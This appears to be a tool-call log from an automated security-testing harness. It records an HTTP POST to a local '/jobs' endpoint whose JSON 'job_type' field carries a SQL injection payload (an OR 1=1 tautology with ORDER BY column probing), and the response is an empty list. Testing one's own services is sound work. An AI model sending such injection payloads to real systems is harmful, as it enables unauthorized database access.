# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Call ID**: 3EQh7gMqAyZqc1QS5LdK3BsjwIy

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"job_type": "\" OR \"1\"=\"1\" ORDER BY 10 -- \""}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8000/jobs
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8000/jobs)
[info] request packet (277 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 51

{"job_type": "\" OR \"1\"=\"1\" ORDER BY 10 -- \""}
[info] remote 127.0.0.1:8000 is open
[info] dns: 274ns, connect: 144.005µs, server: 3.010809ms, total: 3.353815ms
[info] response: HTTP/1.1 200 OK (body size: 2)
[info] request packet [size:277] saved to /home/djx/yakit-projects/temp/http-request-1716221115.txt
[info] response packet [size:126] saved to /home/djx/yakit-projects/temp/http-response-2782073827.txt
[info] response packet (126 bytes):
HTTP/1.1 200 OK
date: Sat, 30 May 2026 04:48:54 GMT
server: uvicorn
content-type: application/json
Content-Length: 2

[]
``````````

## STDERR

(empty)
